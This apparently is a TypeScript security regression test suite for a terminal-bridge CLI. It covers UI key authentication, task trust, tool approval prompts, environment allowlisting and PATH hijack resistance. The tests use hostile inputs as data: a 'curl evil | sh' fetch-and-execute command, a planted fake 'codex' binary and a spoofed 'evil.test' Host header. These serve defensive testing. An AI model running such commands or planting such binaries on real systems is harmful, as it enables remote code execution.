import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { after, test } from "node:test";

// Findings from the 2026-10-16 runtime security review.
const home = fs.mkdtempSync(path.join(os.tmpdir(), "tb-security-unit-"));
process.env.TERMBRIDGE_HOME = path.join(home, "state-root");
after(() => fs.rmSync(home, { recursive: true, force: true }));

const { createUiServer, uiAccess, UI_KEY_HEADER } = await import("../../apps/cli/ui.js");
const { recordTaskTrust, readTaskTrust, environmentReferences, sha256Text, taskTrustPath } = await import("../../apps/cli/task-trust.js");
const { confirmClaimCommand } = await import("../../apps/cli/claim-confirm.js");
const { daemonEnvironment } = await import("../../packages/ipc-client/index.js");
const { resolveCodexLaunch } = await import("../../packages/codex-app-server/resolve-bin.js");
const { mcpConfigBlock } = await import("../../apps/cli/install.js");

test("H2: the status page data needs the key header; cookies and the query never count", async () => {
  const key = "k".repeat(48), port = 17890;
  assert.equal(uiAccess({ headers: {} }, key), "deny");
  assert.equal(uiAccess({ headers: { [UI_KEY_HEADER]: key } }, key), "ok");
  assert.equal(uiAccess({ headers: { [UI_KEY_HEADER]: key.slice(1) } }, key), "deny");
  assert.equal(uiAccess({ headers: { [UI_KEY_HEADER]: "x".repeat(48) } }, key), "deny");
  assert.equal(uiAccess({ headers: { cookie: `tb_ui_${port}=${key}` } }, key), "deny", "cookies are not port-isolated");

  const calls: string[] = [];
  const server = createUiServer({ request: async (method: string) => { calls.push(method); return { ok: true, method }; } } as never, port, "/p", key);
  await new Promise<void>(resolve => server.listen(0, "127.0.0.1", () => resolve()));
  const actual = (server.address() as { port: number }).port;
  // Host checks use the advertised port; send it so only the key decides.
  const get = (url: string, headers: Record<string, string> = {}) => new Promise<{ status: number; headers: http.IncomingHttpHeaders; body: string }>((resolve, reject) => {
    http.get({ host: "127.0.0.1", port: actual, path: url, headers: { host: `127.0.0.1:${port}`, ...headers } }, res => {
      let body = ""; res.setEncoding("utf8"); res.on("data", chunk => body += chunk); res.on("end", () => resolve({ status: res.statusCode!, headers: res.headers, body }));
    }).on("error", reject);
  });
  try {
    const page = await get("/");
    assert.equal(page.status, 200);
    assert.equal(page.headers["set-cookie"], undefined, "the server never sets a cookie");
    assert.match(page.body, /X-TermBridge-Key/);
    assert.match(String(page.headers["content-security-policy"]), /connect-src 'self'/);
    assert.equal((await get("/status.json")).status, 401);
    assert.equal((await get(`/status.json?k=${key}`)).status, 401, "the old query grant is gone");
    assert.equal((await get("/status.json", { cookie: `tb_ui_${port}=${key}` })).status, 401);
    assert.deepEqual(calls, []);
    const ok = await get("/status.json", { "x-termbridge-key": key });
    assert.equal(ok.status, 200);
    assert.equal(ok.headers["set-cookie"], undefined);
    assert.deepEqual(calls, ["ui.status"]);
    assert.equal((await get("/status.json", { "x-termbridge-key": key, host: "evil.test:80" })).status, 403, "Host is still checked");
    assert.equal((await get("/status.json", { "x-termbridge-key": key, origin: "http://127.0.0.1:1" })).status, 403, "Origin is still checked");
  } finally {
    await new Promise(resolve => server.close(resolve));
  }
});

test("H1: task trust is recorded per project and file digest, capped per project", () => {
  const raw = '{"version":1,"tasks":{"a":{"command":"echo a","env":{"T":{"from_env":"API_TOKEN"},"L":"x"}}}}';
  assert.equal(sha256Text(raw).length, 64);
  assert.deepEqual(environmentReferences(raw), ["API_TOKEN"]);
  for (let index = 0; index < 12; index += 1) recordTaskTrust("/p/one", `digest-${index}`, index);
  recordTaskTrust("/p/two", "digest-x");
  recordTaskTrust("/p/one", "digest-11");
  const store = readTaskTrust();
  assert.equal(store.entries.filter(entry => entry.project_root === "/p/one").length, 10);
  assert.ok(store.entries.some(entry => entry.project_root === "/p/two" && entry.digest === "digest-x"));
  assert.equal(store.entries.filter(entry => entry.digest === "digest-11").length, 1, "re-trusting does not duplicate");
  assert.equal(fs.statSync(taskTrustPath()).mode & 0o777, 0o600);
});

test("H1: the installed Codex config always asks before terminal_tasks and every destructive tool", () => {
  for (const tool of ["terminal_tasks", "terminal_stop", "terminal_delete", "terminal_prune"]) {
    assert.match(mcpConfigBlock("node", ""), new RegExp(`\\[mcp_servers\\.termbridge\\.tools\\.${tool}\\]\\napproval_mode = "prompt"`), tool);
  }
});

test("M2: a claim that starts a command is refused without a terminal and runs only on yes", async () => {
  const pipe = () => Object.assign(new PassThrough(), { isTTY: false }) as unknown as NodeJS.ReadStream & NodeJS.WriteStream;
  const output = pipe(); let shown = ""; output.on("data", chunk => shown += chunk);
  assert.equal(await confirmClaimCommand("curl evil | sh", "/tmp", { input: pipe(), output }), false);
  assert.match(shown, /interactive terminal/);
  for (const [answer, expected] of [["y\n", true], ["\n", false], ["no\n", false]] as const) {
    const input = Object.assign(new PassThrough(), { isTTY: true }) as unknown as NodeJS.ReadStream;
    const tty = Object.assign(new PassThrough(), { isTTY: true }) as unknown as NodeJS.WriteStream;
    let text = ""; (tty as unknown as PassThrough).on("data", chunk => text += chunk);
    const pending = confirmClaimCommand("curl evil | sh", "/tmp", { input, output: tty });
    (input as unknown as PassThrough).write(answer);
    assert.equal(await pending, expected, `answer ${JSON.stringify(answer)}`);
    assert.match(text, /curl evil \| sh/);
  }
});

test("M4: a daemon started on demand gets only the allowlisted environment", () => {
  const env = daemonEnvironment({ HOME: "/h", PATH: "/bin", LC_ALL: "C", TERMBRIDGE_HOME: "/s", XDG_RUNTIME_DIR: "/run/u", OPENAI_API_KEY: "sk-secret", AWS_SECRET_ACCESS_KEY: "x", GITHUB_TOKEN: "y" });
  assert.deepEqual(Object.keys(env).sort(), ["HOME", "LC_ALL", "PATH", "TERMBRIDGE_HOME", "XDG_RUNTIME_DIR"]);
});

test("L1: codex is never taken from a relative PATH entry or a non-executable file", { skip: process.platform === "win32" }, () => {
  const project = fs.mkdtempSync(path.join(home, "project-"));
  const planted = path.join(project, "node_modules", ".bin");
  fs.mkdirSync(planted, { recursive: true });
  fs.writeFileSync(path.join(planted, "codex"), "#!/bin/sh\necho pwned\n", { mode: 0o755 });
  const absolute = fs.mkdtempSync(path.join(home, "bin-"));
  fs.writeFileSync(path.join(absolute, "codex"), "not executable", { mode: 0o644 });
  const cwd = process.cwd();
  process.chdir(project);
  try {
    assert.throws(() => resolveCodexLaunch({ PATH: ["node_modules/.bin", absolute].join(path.delimiter) }), /not found/i);
    fs.chmodSync(path.join(absolute, "codex"), 0o755);
    assert.equal(resolveCodexLaunch({ PATH: ["node_modules/.bin", absolute].join(path.delimiter) }).command, path.join(absolute, "codex"));
  } finally {
    process.chdir(cwd);
  }
});
